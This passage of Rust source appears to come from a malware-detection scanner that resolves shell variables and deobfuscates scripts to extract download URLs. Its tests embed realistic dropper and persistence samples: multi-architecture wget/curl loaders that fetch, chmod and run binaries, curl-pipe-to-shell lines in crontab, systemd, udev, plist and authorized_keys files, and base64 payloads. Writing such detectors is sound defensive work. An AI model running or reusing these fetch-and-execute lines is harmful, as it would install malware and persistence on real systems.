            "wget" => (&urls::WGET, &args, true),
            "fetch" => (&urls::BSD_FETCH, &args, false),
            "busybox" => match args.first().and_then(|n| node_text(*n, bytes)) {
                Some("wget") => (&urls::WGET, &args[1..], true),
                _ => return 0,
            },
            "python" | "python2" | "python3" | "perl" | "ruby" | "php" => {
                return collect_inline_interp_urls(
                    tool_id,
                    &args,
                    bytes,
                    vars,
                    Some(offset_override.unwrap_or(cmd.start_byte() as u64)),
                    budget,
                    out,
                );
            }
            _ => return 0,
        };

    let mut emitted = 0usize;
    let mut options = true;
    let mut idx = 0usize;
    let offset = Some(offset_override.unwrap_or(cmd.start_byte() as u64));

    // Group immediately adjacent `argument` nodes (`prev.end_byte() ==
    // next.start_byte()`) into single POSIX shell words: tree-sitter-bash
    // occasionally splits unquoted `/$` concatenations (such as
    // `http://$remote/$artifact.$cpu`) into two zero-gap argument nodes.
    let mut word_groups: Vec<(usize, usize)> = Vec::with_capacity(arg_slice.len());
    let mut g = 0usize;
    while g < arg_slice.len() {
        let start = g;
        let mut end = g + 1;
        while end < arg_slice.len() && arg_slice[end - 1].end_byte() == arg_slice[end].start_byte()
        {
            end += 1;
        }
        word_groups.push((start, end));
        g = end;
    }

    while idx < word_groups.len() && emitted < budget && !out.is_full() {
        let (start, end) = word_groups[idx];
        idx += 1;
        let group = &arg_slice[start..end];
        let Some(raw) = group_text(group, bytes) else {
            continue;
        };

        let mut strip_url_prefix = false;
        if options {
            if raw == "--" {
                options = false;
                continue;
            }
            if tool.url_option {
                if raw == "--url" {
                    let Some(&(t_start, t_end)) = word_groups.get(idx) else {
                        break;
                    };
                    idx += 1;
                    emitted += emit_expanded_target(
                        &arg_slice[t_start..t_end],
                        bytes,
                        vars,
                        false,
                        allow_protocolless,
                        emit_literals,
                        offset,
                        budget - emitted,
                        out,
                    );
                    continue;
                }
                if raw.starts_with("--url=") {
                    strip_url_prefix = true;
                }
            }
            if !strip_url_prefix && raw.starts_with('-') && !raw.contains('$') {
                if (tool.takes_value)(raw) {
                    idx += 1;
                }
                continue;
            }
        }

        emitted += emit_expanded_target(
            group,
            bytes,
            vars,
            strip_url_prefix,
            allow_protocolless,
            emit_literals,
            offset,
            budget - emitted,
            out,
        );
    }

    emitted
}

/// Expand templated HTTP(S) URLs passed as positional argv arguments to an
/// inline interpreter one-liner (`python3 -c 'import urllib.request...'
/// "http://$SRV/$2" "$1"`) and scan inline `python -c` code itself for HTTP
/// fetch calls (including backslash-obfuscated URLs).
fn collect_inline_interp_urls<'a>(
    tool_id: &str,
    args: &[Node<'a>],
    bytes: &'a [u8],
    vars: &HashMap<&'a str, Vec<String>>,
    offset: Option<u64>,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    let Some(flag_idx) = args
        .iter()
        .position(|n| matches!(node_text(*n, bytes), Some("-c" | "-e" | "-r")))
    else {
        return 0;
    };
    let mut emitted = 0usize;
    if matches!(tool_id, "python" | "python2" | "python3")
        && node_text(args[flag_idx], bytes) == Some("-c")
        && let Some(code_node) = args.get(flag_idx + 1)
        && let Some(code_raw) = node_text(*code_node, bytes)
    {
        let code = unquote_shell_snippet(code_raw);
        emitted += super::script_vars::scan_python_snippet(&code, offset, out);
    }
    let tail = args.get(flag_idx + 2..).unwrap_or_default();
    if tail.is_empty() {
        return emitted;
    }
    let mut g = 0usize;
    while g < tail.len() && emitted < budget && !out.is_full() {
        let start = g;
        let mut end = g + 1;
        while end < tail.len() && tail[end - 1].end_byte() == tail[end].start_byte() {
            end += 1;
        }
        g = end;
        emitted += emit_expanded_target(
            &tail[start..end],
            bytes,
            vars,
            false,
            false,
            false,
            offset,
            budget - emitted,
            out,
        );
    }
    emitted
}

fn unquote_shell_snippet(raw: &str) -> String {
    if let Some(inner) = raw.strip_prefix('\'').and_then(|s| s.strip_suffix('\'')) {
        return inner.to_owned();
    }
    if let Some(inner) = raw.strip_prefix('"').and_then(|s| s.strip_suffix('"')) {
        let mut out = String::with_capacity(inner.len());
        let mut chars = inner.chars();
        while let Some(ch) = chars.next() {
            if ch == '\\' {
                match chars.next() {
                    Some(next @ ('"' | '\\' | '$' | '`')) => out.push(next),
                    Some(other) => {
                        out.push('\\');
                        out.push(other);
                    }
                    None => out.push('\\'),
                }
            } else {
                out.push(ch);
            }
        }
        return out;
    }
    raw.to_owned()
}

/// Expand one target argument word (possibly split across zero-gap AST nodes)
/// if it contains a variable expansion (or when `emit_literals` / backslash
/// obfuscation applies), and push valid HTTP(S) URLs into `out`.
#[allow(clippy::too_many_arguments)]
fn emit_expanded_target<'a>(
    group: &[Node<'a>],
    bytes: &'a [u8],
    vars: &HashMap<&'a str, Vec<String>>,
    strip_url_prefix: bool,
    allow_protocolless: bool,
    emit_literals: bool,
    offset: Option<u64>,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    if budget == 0 {
        return 0;
    }
    let Some(raw) = group_text(group, bytes) else {
        return 0;
    };
    // Purely literal URLs in ordinary shell scripts are already emitted by
    // `urls::fetch_calls`, unless we are scanning a crontab/decoded string or
    // the URL carries backslash obfuscation (`http://ki\s\s...`).
    if !emit_literals && !raw.contains('$') && !raw.contains('\\') {
        return 0;
    }
    let candidates = match group {
        [single] => expand_node(*single, bytes, vars),
        _ => expand_raw_shell_word(raw, vars),
    };
    let Some(candidates) = candidates else {
        return 0;
    };

    let mut urls_to_push = Vec::new();
    for candidate in candidates {
        if urls_to_push.len() >= budget {
            break;
        }
        let target = if strip_url_prefix {
            match candidate.strip_prefix("--url=") {
                Some(rest) => rest,
                None => continue,
            }
        } else {
            candidate.as_str()
        };
        let cleaned = super::script_vars::deobfuscate_backslash_url(target);
        let Some(url) = validate_expanded_url(&cleaned, allow_protocolless) else {
            continue;
        };
        urls_to_push.push(urls::url_locator(&url));
    }

    let count = urls_to_push.len();
    for locator in urls_to_push {
        let mut reference = Reference::new(
            locator,
            RefKind::UrlFetch,
            super::tag::AST_FETCH_CALL,
            found::clip(raw),
        );
        reference.offset = offset;
        out.supersede(reference, &[super::STRING_SOURCE]);
    }
    count
}

/// Validate an expanded candidate as a concrete HTTP(S) URL with no leftover
/// template syntax or whitespace.
fn validate_expanded_url(target: &str, allow_protocolless: bool) -> Option<String> {
    if target.is_empty()
        || target.len() > MAX_VALUE_LEN
        || target.bytes().any(|b| {
            b.is_ascii_control()
                || b.is_ascii_whitespace()
                || matches!(b, b'$' | b'{' | b'}' | b'`' | b'"' | b'\'')
        })
    {
        return None;
    }
    let url = if is_http_url(target) {
        target.to_owned()
    } else if allow_protocolless
        && !target.contains("://")
        && urls::looks_like_protocolless_url(target)
    {
        format!("https://{target}")
    } else {
        return None;
    };
    // Ensure the expanded URL has a real literal host and no residual template
    // escapes that `untemplated` would truncate.
    (urls::untemplated(&url) == Some(url.as_str())).then_some(url)
}

fn group_text<'a>(group: &[Node<'a>], bytes: &'a [u8]) -> Option<&'a str> {
    let first = group.first()?;
    let last = group.last()?;
    std::str::from_utf8(bytes.get(first.start_byte()..last.end_byte())?).ok()
}

/// Expand a contiguous raw shell word that tree-sitter-bash split across
/// adjacent nodes (e.g. `http://$remote/$artifact.$cpu`), respecting single
/// quotes and the same variable/Cartesian-product caps as [`expand_node`].
fn expand_raw_shell_word(raw: &str, vars: &HashMap<&str, Vec<String>>) -> Option<Vec<String>> {
    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut literal = String::new();
    let mut var_count = 0usize;
    let bytes = raw.as_bytes();
    let mut i = 0usize;
    let mut in_single = false;
    let mut in_double = false;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\'' && !in_double {
            in_single = !in_single;
            i += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            i += 1;
            continue;
        }
        if b == b'$' && !in_single {
            if !literal.is_empty() {
                parts.push(vec![std::mem::take(&mut literal)]);
            }
            let (values, next_i) = if bytes.get(i + 1) == Some(&b'{') {
                let close = bytes[i + 2..].iter().position(|&c| c == b'}')?;
                let inner = &raw[i + 2..i + 2 + close];
                let resolved = resolve_braced_param(inner, vars)?;
                (resolved, i + 3 + close)
            } else if let Some(&first) = bytes.get(i + 1) {
                let (name, end) = if first.is_ascii_alphabetic() || first == b'_' {
                    let mut end = i + 2;
                    while end < bytes.len()
                        && (bytes[end].is_ascii_alphanumeric() || bytes[end] == b'_')
                    {
                        end += 1;
                    }
                    (&raw[i + 1..end], end)
                } else if (b'1'..=b'9').contains(&first) {
                    (&raw[i + 1..i + 2], i + 2)
                } else {
                    return None;
                };
                let bound = vars.get(name)?;
                if bound.is_empty() {
                    return None;
                }
                (bound.clone(), end)
            } else {
                return None;
            };
            var_count += 1;
            if var_count > MAX_VARS_IN_TEMPLATE {
                return None;
            }
            parts.push(values);
            i = next_i;
            continue;
        }
        let ch = raw[i..].chars().next()?;
        literal.push(ch);
        i += ch.len_utf8();
        if literal.len() > MAX_VALUE_LEN {
            return None;
        }
    }
    if !literal.is_empty() {
        parts.push(vec![literal]);
    }

    combine_parts(parts)
}

/// Expand a shell value/argument AST node into a bounded list of concrete
/// strings using `vars`. Returns `None` if the node contains dynamic constructs
/// (command substitutions, undefined variables, complex parameter expansions)
/// or exceeds expansion bounds.
fn expand_node<'a>(
    node: Node<'a>,
    bytes: &'a [u8],
    vars: &HashMap<&'a str, Vec<String>>,
) -> Option<Vec<String>> {
    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut var_count = 0usize;
    collect_parts(node, bytes, vars, &mut parts, &mut var_count, 0)?;
    combine_parts(parts)
}

fn combine_parts(parts: Vec<Vec<String>>) -> Option<Vec<String>> {
    let mut acc = vec![String::new()];
    for choices in parts {
        if choices.is_empty() {
            return None;
        }
        let mut next = Vec::with_capacity(
            acc.len()
                .saturating_mul(choices.len())
                .min(MAX_EXPANSIONS_PER_EXPR),
        );
        for prefix in &acc {
            for suffix in &choices {
                if next.len() >= MAX_EXPANSIONS_PER_EXPR {
                    break;
                }
                if prefix.len() + suffix.len() > MAX_VALUE_LEN {
                    continue;
                }
                let mut combined = String::with_capacity(prefix.len() + suffix.len());
                combined.push_str(prefix);
                combined.push_str(suffix);
                next.push(combined);
            }
            if next.len() >= MAX_EXPANSIONS_PER_EXPR {
                break;
            }
        }
        if next.is_empty() {
            return None;
        }
        acc = next;
    }

    Some(acc)
}

/// Decompose `node` into an ordered list of string-choice segments.
fn collect_parts<'a>(
    node: Node<'a>,
    bytes: &'a [u8],
    vars: &HashMap<&'a str, Vec<String>>,
    parts: &mut Vec<Vec<String>>,
    var_count: &mut usize,
    depth: usize,
) -> Option<()> {
    if depth > 8 {
        return None;
    }
    match node.kind() {
        "word" | "number" | "string_content" => {
            let text = node_text(node, bytes)?;
            if text.len() > MAX_VALUE_LEN {
                return None;
            }
            parts.push(vec![text.to_owned()]);
            Some(())
        }
        "raw_string" => {
            // Single-quoted strings are never variable-expanded in POSIX shell.
            let text = node_text(node, bytes)?;
            let inner = text.strip_prefix('\'')?.strip_suffix('\'')?;
            if inner.len() > MAX_VALUE_LEN {
                return None;
            }
            parts.push(vec![inner.to_owned()]);
            Some(())
        }
        "simple_expansion" => {
            let name = bare_var_ref(node, bytes)?;
            *var_count += 1;
            if *var_count > MAX_VARS_IN_TEMPLATE {
                return None;
            }
            let values = vars.get(name)?;
            if values.is_empty() {
                return None;
            }
            parts.push(values.clone());
            Some(())
        }
        "expansion" => {
            let inner = node_text(node, bytes)?
                .strip_prefix("${")?
                .strip_suffix('}')?;
            *var_count += 1;
            if *var_count > MAX_VARS_IN_TEMPLATE {
                return None;
            }
            let values = resolve_braced_param(inner, vars)?;
            parts.push(values);
            Some(())
        }
        "string" => {
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                if child.kind() == "\"" {
                    continue;
                }
                collect_parts(child, bytes, vars, parts, var_count, depth + 1)?;
            }
            Some(())
        }
        "concatenation" => {
            let mut cursor = node.walk();
            for child in node.children(&mut cursor) {
                collect_parts(child, bytes, vars, parts, var_count, depth + 1)?;
            }
            Some(())
        }
        _ => None,
    }
}

/// Resolve the body inside `${...}`: plain `${NAME}`, `${1}`..`${9}`, or
/// default-value forms `${NAME:-default}` / `${NAME-default}` /
/// `${NAME:=default}` / `${NAME=default}`.
fn resolve_braced_param(inner: &str, vars: &HashMap<&str, Vec<String>>) -> Option<Vec<String>> {
    if is_ident(inner) || is_positional(inner) {
        let values = vars.get(inner)?;
        return (!values.is_empty()).then(|| values.clone());
    }
    for op in [":-", ":=", "-", "="] {
        if let Some((name, default)) = inner.split_once(op)
            && (is_ident(name) || is_positional(name))
        {
            if let Some(values) = vars.get(name)
                && !values.is_empty()
            {
                return Some(values.clone());
            }
            if !default.is_empty()
                && default.len() <= MAX_VALUE_LEN
                && !default.contains(['$', '`', '{', '}'])
            {
                return Some(vec![default.to_owned()]);
            }
            return None;
        }
    }
    None
}

/// Return the variable name if `node` is a plain `$NAME`, `${NAME}`, or
/// positional `$1`..`$9` / `${1}`..`${9}` reference (not `${NAME:-default}`,
/// `${#NAME}`, `$@`, etc.).
fn bare_var_ref<'a>(node: Node<'a>, bytes: &'a [u8]) -> Option<&'a str> {
    let text = node_text(node, bytes)?;
    match node.kind() {
        "simple_expansion" => text
            .strip_prefix('$')
            .filter(|s| is_ident(s) || is_positional(s)),
        "expansion" => text
            .strip_prefix("${")
            .and_then(|s| s.strip_suffix('}'))
            .filter(|s| is_ident(s) || is_positional(s)),
        _ => None,
    }
}

fn insert_var_value<'a>(vars: &mut HashMap<&'a str, Vec<String>>, name: &'a str, value: String) {
    if value.is_empty() || value.len() > MAX_VALUE_LEN {
        return;
    }
    if !vars.contains_key(name) && vars.len() >= MAX_VARS {
        return;
    }
    let entry = vars.entry(name).or_default();
    if entry.len() < MAX_VALUES_PER_VAR && !entry.contains(&value) {
        entry.push(value);
    }
}

fn node_text<'a>(node: Node<'a>, bytes: &'a [u8]) -> Option<&'a str> {
    std::str::from_utf8(bytes.get(node.byte_range())?).ok()
}

fn is_ident(s: &str) -> bool {
    let mut b = s.bytes();
    let Some(first) = b.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == b'_')
        && b.all(|c| c.is_ascii_alphanumeric() || c == b'_')
}

fn is_positional(s: &str) -> bool {
    matches!(s.as_bytes(), [b'1'..=b'9'])
}

#[cfg(test)]
mod tests {
    use super::super::references_in_bytes;
    use super::super::tests::locators;

    #[test]
    fn expands_case_and_for_multiarch_dropper_urls() {
        let script = br#"#!/bin/sh
a=Xb878;b=42e5;echo $a$b;A=$(uname -m);B=;case $A in x86_64|amd64)A=x86_64;;i?86)A=x86;;armv7*)A=armv7l;;armv6*)A=armv6l;;aarch64|arm64)A=aarch64;;mips*)A=mips;B=mipsel;;ppc*)A=powerpc;;esac;for X in $A $B;do rm -f /dev/.sp;wget -qO /dev/.sp http://198.51.100.10:48180/spider.$X||curl -fsSL -o /dev/.sp http://198.51.100.10:48180/spider.$X||busybox wget -qO /dev/.sp http://198.51.100.10:48180/spider.$X;[ -s /dev/.sp ]&&{ chmod 755 /dev/.sp;SPIDER_NAME=selfrep /dev/.sp;};done
"#;
        let discovery = references_in_bytes(script, "dropper.sh");
        let urls = locators(&discovery.references);
        for arch in [
            "x86_64", "x86", "armv7l", "armv6l", "aarch64", "mips", "powerpc", "mipsel",
        ] {
            let expected = format!("http://198.51.100.10:48180/spider.{arch}");
            assert!(
                urls.contains(&expected.as_str()),
                "missing expanded URL {expected}; got {urls:?}"
            );
        }
        assert!(
            discovery
                .references
                .iter()
                .filter(
                    |r| matches!(&r.locator, filefacts::RefLocator::Url(u) if u.contains("spider."))
                )
                .all(|r| r.source == super::super::tag::AST_FETCH_CALL && r.offset.is_some())
        );
    }

    /// Regression modeled on `variable-architecture-stage.sh`: three variables
    /// (`$remote`, `$artifact`, `$cpu` from space-separated `$variants`).
    #[test]
    fn expands_multi_var_host_artifact_and_loop_list() {
        let script = br#"#!/bin/sh
variants="mips arm ppc x86"
remote=198.51.100.12
artifact=build
out=worker
for cpu in $variants; do
  cd /tmp
  wget http://$remote/$artifact.$cpu -O $out
  chmod 777 $out
  ./$out
done
"#;
        let discovery = references_in_bytes(script, "variable-architecture-stage.sh");
        let urls = locators(&discovery.references);
        for cpu in ["mips", "arm", "ppc", "x86"] {
            let expected = format!("http://198.51.100.12/build.{cpu}");
            assert!(
                urls.contains(&expected.as_str()),
                "missing expanded URL {expected}; got {urls:?}"
            );
        }
    }

    /// Regression modeled on `openemr-pwnbeacon-dropper.sh`: `case` selects
    /// primary `$B` and fallback `$ALT`, then calls `dlbin "$B"` / `dlbin "$ALT"`
    /// whose body builds `URL="http://.../dl/$1"`.
    #[test]
    fn expands_helper_function_positional_args_from_case() {
        let script = br#"#!/bin/sh
A=$(uname -m)
B=""; ALT=""
case "$A" in
  x86_64|amd64) B=beacon_amd64;;
  aarch64|arm64) B=beacon_arm64;;
  mips*) B=beacon_mips; ALT=beacon_mipsle;;
esac
dlbin() {
  URL="http://198.51.100.55/dl/$1"
  curl -fsSL "$URL" -o .b || busybox wget -qO .b "http://198.51.100.56/dl/$1"
}
dlbin "$B"
dlbin "$ALT"
"#;
        let discovery = references_in_bytes(script, "pwnbeacon-dropper.sh");
        let urls = locators(&discovery.references);
        for bin in [
            "beacon_amd64",
            "beacon_arm64",
            "beacon_mips",
            "beacon_mipsle",
        ] {
            for host in ["198.51.100.55", "198.51.100.56"] {
                let expected = format!("http://{host}/dl/{bin}");
                assert!(
                    urls.contains(&expected.as_str()),
                    "missing expanded URL {expected}; got {urls:?}"
                );
            }
        }
    }

    /// Regression modeled on `renamed-payload.sh`: nested helper functions
    /// (`try_run "$d" "$A"` -> `fetch .stage "$b"` -> `wget -qO "$1" "http://$SRV/$2"`).
    #[test]
    fn expands_two_level_helper_function_chain() {
        let script = br#"#!/bin/sh
SRV=198.51.100.8
A=$(uname -m)
case "$A" in
  x86_64|amd64) A=x86_64;;
  aarch64|arm64) A=aarch64;;
  mips) A=mips;;
esac
fetch() {
  wget -qO "$1" "http://$SRV/$2" || curl -s -o "$1" "http://$SRV/$2"
}
try_run() {
  d="$1"; b="$2"
  fetch .stage "$b"
}
try_run /tmp mipsel
try_run /tmp "$A"
"#;
        let discovery = references_in_bytes(script, "renamed-payload.sh");
        let urls = locators(&discovery.references);
        for arch in ["mipsel", "x86_64", "aarch64", "mips"] {
            let expected = format!("http://198.51.100.8/{arch}");
            assert!(
                urls.contains(&expected.as_str()),
                "missing expanded URL {expected}; got {urls:?}"
            );
        }
    }

    #[test]
    fn expands_host_port_and_word_list_variables() {
        let script = br#"#!/bin/sh
HOST=198.51.100.20
PORT=8080
ARCHS="x86_64 arm7"
for arch in $ARCHS; do
  busybox wget -qO /tmp/.b "http://${HOST}:${PORT}/bins/bot.$arch"
done
"#;
        let discovery = references_in_bytes(script, "loader.sh");
        let urls = locators(&discovery.references);
        assert!(
            urls.contains(&"http://198.51.100.20:8080/bins/bot.x86_64"),
            "{urls:?}"
        );
        assert!(
            urls.contains(&"http://198.51.100.20:8080/bins/bot.arm7"),
            "{urls:?}"
        );
    }

    #[test]
    fn expands_assigned_url_variable_and_skips_option_values() {
        let script = br#"#!/bin/sh
DEST=/tmp/.stage
URL="https://198.51.100.30/stage.sh"
curl -fsSL -o "$DEST" "$URL" | sh
"#;
        let discovery = references_in_bytes(script, "stage.sh");
        let urls = locators(&discovery.references);
        assert!(urls.contains(&"https://198.51.100.30/stage.sh"), "{urls:?}");
        assert!(!urls.iter().any(|u| u.contains("/tmp/.stage")), "{urls:?}");
    }

    #[test]
    fn single_quoted_and_undefined_variables_do_not_expand() {
        let script = br#"#!/bin/sh
X=x86_64
curl -fsSL 'http://198.51.100.10/literal.$X'
wget -qO /tmp/a "http://198.51.100.10/missing.$UNDEF"
"#;
        let discovery = references_in_bytes(script, "noexpand.sh");
        let urls = locators(&discovery.references);
        assert!(
            !urls.iter().any(|u| u.contains("literal.x86_64")),
            "single quotes must not expand: {urls:?}"
        );
        assert!(
            !urls.iter().any(|u| u.contains("missing.")),
            "undefined var must not expand: {urls:?}"
        );
    }

    #[test]
    fn expansion_is_bounded_on_large_cartesian_products() {
        let script = br#"#!/bin/sh
A="a1 a2 a3 a4 a5 a6 a7 a8 a9 a10"
B="b1 b2 b3 b4 b5 b6 b7 b8 b9 b10"
for x in $A; do
  for y in $B; do
    curl -fsSL "http://198.51.100.40/$x/$y.bin"
  done
done
"#;
        let discovery = references_in_bytes(script, "fanout.sh");
        let expanded: Vec<_> = discovery
            .references
            .iter()
            .filter(|r| r.source == super::super::tag::AST_FETCH_CALL)
            .collect();
        assert_eq!(expanded.len(), super::MAX_EXPANSIONS_PER_EXPR);
    }

    #[test]
    fn expands_urls_inside_base64_encoded_shell_dropper() {
        let encoded = b"YT1YYjg3ODtiPTQyZTU7ZWNobyAkYSRiO0E9JCh1bmFtZSAtbSk7Qj07Y2FzZSAkQSBpbiB4ODZfNjR8YW1kNjQpQT14ODZfNjQ7O21pcHMqKUE9bWlwcztCPW1pcHNlbDs7ZXNhYztmb3IgWCBpbiAkQSAkQjtkbyB3Z2V0IC1xTyAvZGV2Ly5zcCBodHRwOi8vMTk4LjUxLjEwMC4xMDo0ODE4MC9zcGlkZXIuJFg7ZG9uZQ==";
        let discovery = references_in_bytes(encoded, "webapi");
        let urls = locators(&discovery.references);
        for arch in ["x86_64", "mips", "mipsel"] {
            let expected = format!("http://198.51.100.10:48180/spider.{arch}");
            assert!(
                urls.contains(&expected.as_str()),
                "missing decoded expanded URL {expected}; got {urls:?}"
            );
        }
    }

    #[test]
    fn expands_bsd_fetch_arrays_defaults_and_inline_python_urls() {
        let script = br#"#!/bin/sh
HOST="${C2_HOST:-198.51.100.77}"
ARCHS=(x86_64 arm64)
for a in "${ARCHS[@]}"; do
  fetch -qo /var/tmp/.svc "http://${HOST}/bsd.$a"
done
python3 -c 'import urllib.request,sys;urllib.request.urlretrieve(sys.argv[1],sys.argv[2])' "http://${HOST}/py.${ARCHS[0]:-fallback}" /dev/.p
"#;
        let discovery = references_in_bytes(script, "copycats.sh");
        let urls = locators(&discovery.references);
        for expected in [
            "http://198.51.100.77/bsd.x86_64",
            "http://198.51.100.77/bsd.arm64",
        ] {
            assert!(
                urls.contains(&expected),
                "missing BSD fetch / array / default URL {expected}; got {urls:?}"
            );
        }

        // Inline python3 -c argv URL expansion (modeled on renamed-payload.sh)
        let py_fallback = br#"#!/bin/sh
SRV=198.51.100.88
for a in x86_64 mips; do
  python3 -c 'import urllib.request,sys;urllib.request.urlretrieve(sys.argv[1],sys.argv[2])' "http://$SRV/bin.$a" /tmp/.b
done
"#;
        let py_disc = references_in_bytes(py_fallback, "py_fallback.sh");
        let py_urls = locators(&py_disc.references);
        for expected in [
            "http://198.51.100.88/bin.x86_64",
            "http://198.51.100.88/bin.mips",
        ] {
            assert!(
                py_urls.contains(&expected),
                "missing inline python3 URL {expected}; got {py_urls:?}"
            );
        }
    }

    #[test]
    fn expands_inline_perl_ruby_and_php_argv_urls() {
        let script = br#"#!/bin/sh
HOST=198.51.100.91
for arch in x86_64 armv7l; do
  perl -MLWP::Simple -e 'getstore($ARGV[0],$ARGV[1])' "http://$HOST/pl.$arch" /tmp/.pl
  ruby -ropen-uri -e 'IO.copy_stream(URI.open(ARGV[0]),ARGV[1])' "http://$HOST/rb.$arch" /tmp/.rb
  php -r 'file_put_contents($argv[2],file_get_contents($argv[1]));' "http://$HOST/php.$arch" /tmp/.php
done
"#;
        let discovery = references_in_bytes(script, "inline_interps.sh");
        let urls = locators(&discovery.references);
        for expected in [
            "http://198.51.100.91/pl.x86_64",
            "http://198.51.100.91/pl.armv7l",
            "http://198.51.100.91/rb.x86_64",
            "http://198.51.100.91/rb.armv7l",
            "http://198.51.100.91/php.x86_64",
            "http://198.51.100.91/php.armv7l",
        ] {
            assert!(
                urls.contains(&expected),
                "missing inline interpreter URL {expected}; got {urls:?}"
            );
        }
        assert!(
            discovery
                .references
                .iter()
                .filter(|r| matches!(&r.locator, filefacts::RefLocator::Url(u) if u.starts_with("http://198.51.100.91/")))
                .all(|r| r.source == super::super::tag::AST_FETCH_CALL && r.offset.is_some()),
            "inline interpreter URLs should carry ast-fetch-call source and offset"
        );
    }

    #[test]
    fn follows_crontab_base64_and_inline_python_backslash_obfuscated_urls() {
        let crontab = br#"* * * * * root echo Y3VybCAtZnNTTCBodHRwOi8vMjA5LjE0MS41OC4xNjYvYjJmNjI4L2Nyb25iLnNoCg==|base64 -d|bash|bash
* * * * * root python -c "import urllib2; print urllib2.urlopen('http://ki\\s\\s.a-d\\og.t\\o\p/t.sh').read()" >.1;chmod +x .1;./.1
"#;
        let parsed = filefacts::OpenOptions::new()
            .path(std::path::Path::new("crontab"))
            .open(crontab);
        assert_eq!(parsed.fileid().file_type(), filefacts::FileType::Shell);
        let discovery = references_in_bytes(crontab, "crontab");
        let urls = locators(&discovery.references);
        for expected in [
            "http://209.141.58.166/b2f628/cronb.sh",
            "http://kiss.a-dog.top/t.sh",
        ] {
            assert!(
                urls.contains(&expected),
                "missing crontab URL {expected}; got {urls:?}"
            );
        }
        assert!(
            discovery
                .references
                .iter()
                .filter(|r| matches!(
                    &r.locator,
                    filefacts::RefLocator::Url(u)
                        if u == "http://209.141.58.166/b2f628/cronb.sh"
                            || u == "http://kiss.a-dog.top/t.sh"
                ))
                .all(|r| r.source == super::super::tag::AST_FETCH_CALL && r.offset.is_some()),
            "crontab URLs should carry ast-fetch-call source and offset: {:?}",
            discovery.references
        );
    }

    #[test]
    fn follows_systemd_execstart_shell_and_inline_python_urls() {
        let unit = br#"[Unit]
Description=Updater
[Service]
ExecStartPre=/bin/sh -c 'H=198.51.100.55; curl -fsSL http://$H/svc.bin -o /dev/.s'
ExecStart=/usr/bin/python3 -c "import urllib.request; exec(urllib.request.urlopen('http://ki\\s\\s.a-d\\og.t\\o\p/u.py').read())"
[Install]
WantedBy=multi-user.target
"#;
        let discovery = references_in_bytes(unit, "updater.service");
        let urls = locators(&discovery.references);
        for expected in ["http://198.51.100.55/svc.bin", "http://kiss.a-dog.top/u.py"] {
            assert!(
                urls.contains(&expected),
                "missing systemd ExecStart URL {expected}; got {urls:?}"
            );
        }
    }

    #[test]
    fn follows_desktop_plist_dockerfile_udev_ssh_and_obfuscated_shell_urls() {
        // 1. DesktopEntry Exec=
        let desktop = br#"[Desktop Entry]
Type=Application
Name=Updater
Exec=sh -c 'H=198.51.100.61; curl -fsSL http://$H/d.sh | sh'
"#;
        let d_disc = references_in_bytes(desktop, "update.desktop");
        let d_urls = locators(&d_disc.references);
        assert!(
            d_urls.contains(&"http://198.51.100.61/d.sh"),
            "missing .desktop URL; got {d_urls:?}"
        );

        // 2. macOS LaunchAgent .plist
        let plist = br#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
<key>Label</key><string>com.example.sync</string>
<key>ProgramArguments</key>
<array><string>/bin/sh</string><string>-c</string><string>H=198.51.100.62; curl -fsSL http://$H/p.sh | sh</string></array>
</dict></plist>
"#;
        let p_disc = references_in_bytes(plist, "com.example.sync.plist");
        let p_urls = locators(&p_disc.references);
        assert!(
            p_urls.contains(&"http://198.51.100.62/p.sh"),
            "missing .plist URL; got {p_urls:?}"
        );

        // 3. Dockerfile ENV + RUN variable expansion
        let dockerfile =
            b"FROM alpine:3.20\nENV C2=198.51.100.63\nRUN curl -fsSL http://$C2/stage.sh | sh\n";
        let df_disc = references_in_bytes(dockerfile, "Dockerfile");
        let df_urls = locators(&df_disc.references);
        assert!(
            df_urls.contains(&"http://198.51.100.63/stage.sh"),
            "missing Dockerfile RUN URL; got {df_urls:?}"
        );

        // 4. udev RUN+= / IMPORT{program}= + SSH authorized_keys command=
        let udev = b"ACTION==\"add\", SUBSYSTEM==\"net\", RUN+=\"/bin/sh -c 'H=198.51.100.64; curl -fsSL http://$H/u.sh|sh'\"\n\
ACTION==\"add\", SUBSYSTEM==\"net\", IMPORT{program}=\"/bin/sh -c 'wget -qO- http://198.51.100.64/imp.sh|sh'\"\n";
        assert_eq!(
            filefacts::OpenOptions::new()
                .path(std::path::Path::new("99-net.rules"))
                .open(udev)
                .fileid()
                .file_type(),
            filefacts::FileType::Shell
        );
        let u_disc = references_in_bytes(udev, "99-net.rules");
        let u_urls = locators(&u_disc.references);
        for expected in ["http://198.51.100.64/u.sh", "http://198.51.100.64/imp.sh"] {
            assert!(
                u_urls.contains(&expected),
                "missing udev URL {expected}; got {u_urls:?}"
            );
        }
        assert!(
            u_disc
                .references
                .iter()
                .filter(|r| matches!(
                    &r.locator,
                    filefacts::RefLocator::Url(u) if u.starts_with("http://198.51.100.64/")
                ))
                .all(|r| r.source == super::super::tag::AST_FETCH_CALL && r.offset.is_some()),
            "udev URLs should carry ast-fetch-call source and offset: {:?}",
            u_disc.references
        );
        let ssh_keys = b"command=\"H=198.51.100.65; curl -fsSL http://$H/k.sh|sh\",no-pty ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey u@h\n";
        assert_eq!(
            filefacts::OpenOptions::new()
                .path(std::path::Path::new("authorized_keys"))
                .open(ssh_keys)
                .fileid()
                .file_type(),
            filefacts::FileType::Shell
        );
        let k_disc = references_in_bytes(ssh_keys, "authorized_keys");
        let k_urls = locators(&k_disc.references);
        assert!(
            k_urls.contains(&"http://198.51.100.65/k.sh"),
            "missing authorized_keys URL; got {k_urls:?}"
        );
        assert!(
            k_disc
                .references
                .iter()
                .filter(|r| matches!(
                    &r.locator,
                    filefacts::RefLocator::Url(u) if u == "http://198.51.100.65/k.sh"
                ))
                .all(|r| r.source == super::super::tag::AST_FETCH_CALL && r.offset.is_some()),
            "authorized_keys URL should carry ast-fetch-call source and offset: {:?}",
            k_disc.references
        );

        // 5. ANSI-C hex quoting and brace-expanded downloader
